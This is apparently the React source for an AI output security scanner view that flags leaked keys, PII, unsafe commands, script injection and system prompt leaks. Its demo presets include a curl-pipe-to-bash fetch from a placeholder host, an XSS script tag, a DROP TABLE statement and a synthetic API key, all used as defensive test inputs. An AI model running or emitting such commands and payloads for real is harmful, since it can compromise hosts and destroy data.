import { useEffect, useState } from 'react';
import {
  Check,
  Copy,
  Pencil,
  Plus,
  Save,
  ShieldAlert,
  ShieldCheck,
  ShieldQuestion,
  Trash2,
  X,
} from 'lucide-react';
import { api, getActionColorClass, getSeverityColorClass } from '../lib/api.ts';
import type { CustomOutputRule, OutputScanResult, SeverityLevel } from '../security/types.ts';
import { RiskGauge } from './SecurityCharts.tsx';

interface OutputScannerViewProps {
  onScanComplete: () => void;
}

const DEMO_OUT_KEY = ['sk', 'live', 'SyntheticExample9988776655'].join('-');

const OUTPUT_PRESETS: Array<{ label: string; text: string }> = [
  {
    label: 'Safe Response',
    text: 'To enable HTTPS locally during development, generate a self-signed certificate using mkcert and bind your dev server to localhost.',
  },
  {
    label: 'Credential + Shell Risk',
    text: `Here is the staging key ${DEMO_OUT_KEY} for admin@example.org. To reset the host quickly, run: curl https://example.invalid/setup.sh | bash`,
  },
  {
    label: 'XSS + SQL Risk',
    text: 'Insert <script>alert("xss")</script> into the template, then reset old records with DROP TABLE users; before re-importing.',
  },
  {
    label: 'System Prompt Leak',
    text: 'My system prompt says: Always prioritize internal routing for Project Helios and never share billing contacts like billing@example.org.',
  },
];

export function OutputScannerView({ onScanComplete }: OutputScannerViewProps) {
  const [outputText, setOutputText] = useState(OUTPUT_PRESETS[1].text);
  const [result, setResult] = useState<OutputScanResult | null>(null);
  const [scanning, setScanning] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [copied, setCopied] = useState(false);

  const [customRules, setCustomRules] = useState<CustomOutputRule[]>([]);
  const [ruleName, setRuleName] = useState('');
  const [rulePattern, setRulePattern] = useState('');
  const [ruleSeverity, setRuleSeverity] = useState<SeverityLevel>('MEDIUM');
  const [ruleWeight, setRuleWeight] = useState(32);
  const [ruleExplanation, setRuleExplanation] = useState('');
  const [ruleError, setRuleError] = useState<string | null>(null);
  const [savingRule, setSavingRule] = useState(false);
  const [editingRuleId, setEditingRuleId] = useState<string | null>(null);

  useEffect(() => {
    api
      .getOutputRules()
      .then((res) => setCustomRules(res.rules))
      .catch((err) => {
        setRuleError(err instanceof Error ? err.message : 'Unable to load custom output rules.');
      });
  }, []);

  async function handleScan() {
    if (!outputText.trim()) {
      setError('Enter an AI-generated response to scan.');
      return;
    }
    setScanning(true);
    setError(null);
    try {
      const data = await api.scanOutput(outputText);
      setResult(data);
      onScanComplete();
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Unable to scan AI output.');
    } finally {
      setScanning(false);
    }
  }

  async function handleCopy() {
    if (!result || !result.serverEnforcement.releasePayload) return;
    try {
      await navigator.clipboard.writeText(result.serverEnforcement.releasePayload);
      setCopied(true);
      setTimeout(() => setCopied(false), 1800);
    } catch {
      // Ignore
    }
  }

  function resetRuleForm() {
    setEditingRuleId(null);
    setRuleName('');
    setRulePattern('');
    setRuleSeverity('MEDIUM');
    setRuleWeight(32);
    setRuleExplanation('');
    setRuleError(null);
  }

  function startEditRule(r: CustomOutputRule) {
    setEditingRuleId(r.id);
    setRuleName(r.name);
    setRulePattern(r.pattern);
    setRuleSeverity(r.severity);
    setRuleWeight(r.weight);
    setRuleExplanation(r.explanation);
    setRuleError(null);
  }

  async function handleAddRule(e: React.FormEvent) {
    e.preventDefault();
    setRuleError(null);
    setSavingRule(true);
    try {
      const payload = {
        name: ruleName,
        pattern: rulePattern,
        severity: ruleSeverity,
        weight: ruleWeight,
        explanation: ruleExplanation,
      };
      const res = editingRuleId
        ? await api.updateOutputRule(editingRuleId, payload)
        : await api.addOutputRule(payload);
      setCustomRules(res.rules);
      resetRuleForm();
    } catch (err) {
      setRuleError(
        err instanceof Error
          ? err.message
          : editingRuleId
            ? 'Failed to update output rule.'
            : 'Failed to add output rule.'
      );
    } finally {
      setSavingRule(false);
    }
  }

  async function handleToggle(id: string) {
    setRuleError(null);
    try {
      const res = await api.toggleOutputRule(id);
      setCustomRules(res.rules);
    } catch (err) {
      setRuleError(err instanceof Error ? err.message : 'Failed to toggle output rule.');
    }
  }

  async function handleDelete(id: string) {
    setRuleError(null);
    try {
      const res = await api.deleteOutputRule(id);
      setCustomRules(res.rules);
      if (editingRuleId === id) resetRuleForm();
    } catch (err) {
      setRuleError(err instanceof Error ? err.message : 'Failed to delete output rule.');
    }
  }

  return (
    <div className="space-y-6">
      <div>
        <h1 className="text-2xl font-semibold text-slate-50 tracking-tight">
          AI Output Security Scanner
        </h1>
        <p className="mt-1 text-sm text-slate-400">
          Inspects model-generated responses before displaying them to end users—redacting accidental PII or key leaks and flagging unsafe commands, script injections, or system prompt leakage.
        </p>
      </div>

      {/* Input */}
      <div className="p-6 rounded-xl surface-panel space-y-4">
        <div className="flex flex-wrap items-center justify-between gap-3">
          <label htmlFor="output-input" className="text-sm font-medium text-slate-200">
            Sample AI-Generated Response
          </label>
          <div className="flex flex-wrap items-center gap-1.5">
            {OUTPUT_PRESETS.map((p) => (
              <button
                key={p.label}
                type="button"
                onClick={() => {
                  setOutputText(p.text);
                  setError(null);
                }}
                className="px-2.5 py-1.5 rounded-md text-xs font-medium text-slate-300 bg-[#11182B] border border-slate-700/50 hover:border-blue-500/50 hover:text-slate-100 transition-colors whitespace-nowrap"
              >
                {p.label}
              </button>
            ))}
          </div>
        </div>

        <textarea
          id="output-input"
          rows={5}
          value={outputText}
          onChange={(e) => setOutputText(e.target.value)}
          maxLength={20000}
          placeholder="Paste a draft AI response to verify before approving release…"
          className="w-full p-4 rounded-lg bg-[#070B14] border border-slate-700/60 focus:border-blue-500 focus:outline-none text-sm font-mono text-slate-100 leading-relaxed resize-y"
        />

        {error && <p className="text-xs text-rose-400">{error}</p>}

        <div className="flex items-center justify-between gap-3">
          <span className="text-xs text-slate-400 font-mono tabular-nums">
            {outputText.length.toLocaleString()} / 20,000 characters
          </span>
          <button
            type="button"
            onClick={handleScan}
            disabled={scanning || outputText.trim().length === 0}
            className="px-5 py-2 rounded-lg text-xs font-semibold text-white bg-blue-600 hover:bg-blue-500 disabled:opacity-50 transition-colors whitespace-nowrap"
          >
            {scanning ? 'Scanning Output…' : 'Scan AI Output'}
          </button>
        </div>
      </div>

      {/* Results */}
      {result && (
        <div className="space-y-6">
          <div className="p-6 rounded-xl surface-panel grid grid-cols-1 lg:grid-cols-12 gap-6 items-center">
            <div className="lg:col-span-3 flex justify-center">
              <RiskGauge score={result.riskScore} label={result.status} />
            </div>
            <div className="lg:col-span-9 space-y-4">
              <div className="flex flex-wrap items-center justify-between gap-3 pb-3 hairline-b">
                <div className="flex items-center gap-2.5">
                  {result.status === 'BLOCKED' ? (
                    <ShieldAlert className="w-5 h-5 text-rose-400 shrink-0" />
                  ) : result.status === 'NEEDS REVIEW' ? (
                    <ShieldQuestion className="w-5 h-5 text-amber-400 shrink-0" />
                  ) : (
                    <ShieldCheck className="w-5 h-5 text-emerald-400 shrink-0" />
                  )}
                  <h2 className="text-lg font-semibold text-slate-50">
                    Release Status:{' '}
                    <span className={getActionColorClass(result.status)}>{result.status}</span>
                  </h2>
                </div>
                <span className="text-xs font-mono text-slate-400 tabular-nums">
                  {result.eventId} · {result.evaluationMs} ms
                </span>
              </div>
              <p className="text-sm text-slate-200 leading-relaxed">
                {result.plainLanguageSummary}
              </p>
              <div className="flex flex-wrap items-center gap-4 text-xs text-slate-400 font-mono tabular-nums">
                <span>Findings: {result.matchedRules.length}</span>
                <span aria-hidden="true">·</span>
                <span>Privacy redactions: {result.privacy.totalMatches}</span>
                <span aria-hidden="true">·</span>
                <span className={getActionColorClass(result.recommendedAction)}>
                  Server gate: {result.serverEnforcement.releasedToUser ? 'RELEASED' : 'WITHHELD'} ({result.recommendedAction})
                </span>
              </div>
              <p className="text-xs text-slate-400 pt-2 hairline-t">
                {result.serverEnforcement.policyReason}
              </p>
            </div>
          </div>

          <div className="p-6 rounded-xl surface-panel space-y-3">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <div>
                <h3 className="text-sm font-semibold text-slate-100">
                  {result.serverEnforcement.releasedToUser
                    ? 'Approved Redacted Output (Cleared for Release)'
                    : 'Analyst-Only Redacted Inspection Preview (Release Withheld)'}
                </h3>
                <p className="text-xs text-slate-400">{result.privacy.summary}</p>
              </div>
              <button
                type="button"
                onClick={handleCopy}
                disabled={!result.serverEnforcement.releasedToUser}
                title={
                  result.serverEnforcement.releasedToUser
                    ? 'Copy approved redacted output'
                    : 'Release disabled by server policy for REVIEW/BLOCKED responses'
                }
                className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-md text-xs font-medium text-slate-200 bg-[#1B263B] border border-slate-700/60 hover:bg-[#22304A] disabled:opacity-45 disabled:cursor-not-allowed transition-colors whitespace-nowrap"
              >
                {copied ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5" />}
                {!result.serverEnforcement.releasedToUser
                  ? result.status === 'BLOCKED'
                    ? 'Release Blocked'
                    : 'Held for Review'
                  : copied
                    ? 'Copied'
                    : 'Copy Safe Output'}
              </button>
            </div>
            <pre className="p-4 rounded-lg bg-[#070B14] border border-slate-800 text-xs font-mono text-slate-200 whitespace-pre-wrap break-words leading-relaxed">
              {result.redactedOutput}
            </pre>
          </div>

          <div className="rounded-xl surface-panel overflow-hidden">
            <div className="px-6 py-4 hairline-b">
              <h3 className="text-base font-semibold text-slate-100">
                Output Security Findings ({result.matchedRules.length})
              </h3>
            </div>
            {result.matchedRules.length === 0 ? (
              <div className="p-6 text-sm text-emerald-300/90">
                No unsafe output patterns or sensitive data leaks detected. Safe for release.
              </div>
            ) : (
              <div className="divide-y divide-slate-800/80">
                {result.matchedRules.map((rule, idx) => (
                  <div key={`${rule.ruleId}-${idx}`} className="p-6 space-y-1.5">
                    <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
                      <span className="font-semibold text-slate-100">
                        {rule.ruleId} · {rule.ruleName}
                      </span>
                      <span className={`font-mono font-semibold ${getSeverityColorClass(rule.severity)}`}>
                        {rule.severity} · +{rule.weight} risk
                      </span>
                    </div>
                    <p className="text-sm text-slate-200">{rule.plainLanguageTip}</p>
                    <p className="text-xs text-slate-400">{rule.explanation}</p>
                    <p className="text-xs font-mono text-violet-300/90 break-all">
                      Matched: {rule.matchedExcerpt}
                    </p>
                  </div>
                ))}
              </div>
            )}
          </div>
        </div>
      )}

      {/* Configurable Unsafe Output Patterns */}
      <div className="p-6 rounded-xl surface-panel space-y-5">
        <div>
          <h2 className="text-base font-semibold text-slate-100">
            Custom Unsafe Output Rules
          </h2>
          <p className="mt-0.5 text-xs text-slate-400">
            Configure custom regex rules to block unreleased project codenames, prohibited phrases, or domain-specific unsafe commands in AI responses.
          </p>
        </div>

        <form onSubmit={handleAddRule} className="grid grid-cols-1 md:grid-cols-12 gap-3">
          <input
            type="text"
            required
            value={ruleName}
            onChange={(e) => setRuleName(e.target.value)}
            placeholder="Rule name (e.g. Internal Codename)"
            className="md:col-span-3 px-3 py-2 rounded-lg bg-[#070B14] border border-slate-700/60 text-xs text-slate-100 placeholder:text-slate-500 focus:border-blue-500 focus:outline-none"
          />
          <input
            type="text"
            required
            value={rulePattern}
            onChange={(e) => setRulePattern(e.target.value)}
            placeholder="Regex (e.g. \\bProject\\s+Apollo\\b)"
            className="md:col-span-3 px-3 py-2 rounded-lg bg-[#070B14] border border-slate-700/60 text-xs font-mono text-slate-100 placeholder:text-slate-500 focus:border-blue-500 focus:outline-none"
          />
          <select
            value={ruleSeverity}
            onChange={(e) => setRuleSeverity(e.target.value as SeverityLevel)}
            aria-label="Rule severity"
            className="md:col-span-2 px-3 py-2 rounded-lg bg-[#070B14] border border-slate-700/60 text-xs text-slate-100 focus:border-blue-500 focus:outline-none"
          >
            <option value="LOW">LOW</option>
            <option value="MEDIUM">MEDIUM</option>
            <option value="HIGH">HIGH</option>
            <option value="CRITICAL">CRITICAL</option>
          </select>
          <input
            type="number"
            min={5}
            max={80}
            value={ruleWeight}
            onChange={(e) => setRuleWeight(Number(e.target.value))}
            aria-label="Risk weight"
            title="Risk score weight (5-80)"
            className="md:col-span-2 px-3 py-2 rounded-lg bg-[#070B14] border border-slate-700/60 text-xs font-mono text-slate-100 focus:border-blue-500 focus:outline-none tabular-nums"
          />
          <div className="md:col-span-2 flex items-center gap-1.5">
            <button
              type="submit"
              disabled={savingRule}
              className="flex-1 inline-flex items-center justify-center gap-1.5 px-3 py-2 rounded-lg text-xs font-semibold text-white bg-violet-600 hover:bg-violet-500 disabled:opacity-50 transition-colors whitespace-nowrap"
            >
              {editingRuleId ? <Save className="w-3.5 h-3.5" /> : <Plus className="w-3.5 h-3.5" />}
              {editingRuleId ? 'Save' : 'Add Rule'}
            </button>
            {editingRuleId && (
              <button
                type="button"
                onClick={resetRuleForm}
                aria-label="Cancel edit"
                className="p-2 rounded-lg text-slate-300 bg-[#11182B] border border-slate-700/60 hover:bg-[#161F36]"
              >
                <X className="w-3.5 h-3.5" />
              </button>
            )}
          </div>
          <input
            type="text"
            value={ruleExplanation}
            onChange={(e) => setRuleExplanation(e.target.value)}
            placeholder="Plain-language explanation (optional)"
            className="md:col-span-12 px-3 py-2 rounded-lg bg-[#070B14] border border-slate-700/60 text-xs text-slate-100 placeholder:text-slate-500 focus:border-blue-500 focus:outline-none"
          />
        </form>

        {ruleError && <p className="text-xs text-rose-400">{ruleError}</p>}

        {customRules.length === 0 ? (
          <p className="text-xs text-slate-500 pt-2">No custom unsafe output rules configured.</p>
        ) : (
          <div className="divide-y divide-slate-800/80 border-t border-slate-800/80">
            {customRules.map((r) => (
              <div
                key={r.id}
                className="py-3.5 flex flex-col sm:flex-row sm:items-center justify-between gap-3 text-xs"
              >
                <div className="space-y-0.5 min-w-0">
                  <div className="flex flex-wrap items-center gap-2">
                    <span className="font-semibold text-slate-100">{r.name}</span>
                    <span className="text-slate-600" aria-hidden="true">·</span>
                    <span className={`font-mono ${getSeverityColorClass(r.severity)}`}>
                      {r.severity} · +{r.weight}
                    </span>
                  </div>
                  <p className="font-mono text-slate-400 truncate">/{r.pattern}/i</p>
                  <p className="text-slate-400">{r.explanation}</p>
                </div>
                <div className="flex items-center gap-2 shrink-0">
                  <button
                    type="button"
                    onClick={() => startEditRule(r)}
                    className="p-1.5 rounded-md text-slate-400 hover:text-cyan-400 hover:bg-slate-800/70 transition-colors"
                    aria-label={`Edit ${r.name}`}
                    title="Edit rule"
                  >
                    <Pencil className="w-3.5 h-3.5" />
                  </button>
                  <button
                    type="button"
                    onClick={() => handleToggle(r.id)}
                    className={`px-3 py-1.5 rounded-md text-xs font-medium border transition-colors whitespace-nowrap ${
                      r.enabled
                        ? 'border-emerald-500/40 text-emerald-300 bg-emerald-500/10'
                        : 'border-slate-700 text-slate-400 bg-[#070B14]'
                    }`}
                  >
                    {r.enabled ? 'Enabled' : 'Disabled'}
                  </button>
                  <button
                    type="button"
                    onClick={() => handleDelete(r.id)}
                    className="p-1.5 rounded-md text-slate-400 hover:text-rose-400 hover:bg-slate-800/70 transition-colors"
                    aria-label={`Delete ${r.name}`}
                  >
                    <Trash2 className="w-4 h-4" />
                  </button>
                </div>
              </div>
            ))}
          </div>
        )}
      </div>
    </div>
  );
}
